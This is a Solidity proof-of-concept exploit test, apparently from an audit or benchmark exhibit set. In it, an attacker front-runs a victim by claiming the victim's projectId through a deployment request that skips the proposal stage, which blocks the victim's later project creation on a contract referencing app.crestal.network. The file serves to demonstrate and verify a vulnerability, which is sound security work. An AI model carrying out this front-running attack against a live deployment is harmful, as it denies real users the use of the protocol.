// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_128_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        string memory rec = "rec";
        string memory url = "https://app.crestal.network";
        string memory proposal = "proposal";

        // Legitimate victim project creation succeeds before the attack.
        bytes32 pidBefore = keccak256("L06-before");
        bytes memory dataBefore = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)", pidBefore, rec, url
        );
        vm.prank(victim);
        (bool okBefore,) = _probe("victimCreateProject", address(blueprint), dataBefore);

        // Attacker pre-empts the victim's intended projectId with a deployment
        // request that bypasses the proposal stage entirely.
        bytes32 pid = keccak256("L06-target");
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);

        // Victim's fresh legitimate proposal creation for the same projectId now reverts.
        bytes memory dataAfter = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)", pid, rec, url
        );
        vm.prank(victim);
        (bool okAfter,) = _probe("victimCreateProject", address(blueprint), dataAfter);

        assertTrue(okBefore, "legit project creation should succeed before attack");
        assertFalse(okAfter, "victim project creation should be blocked after attack");
    }
}

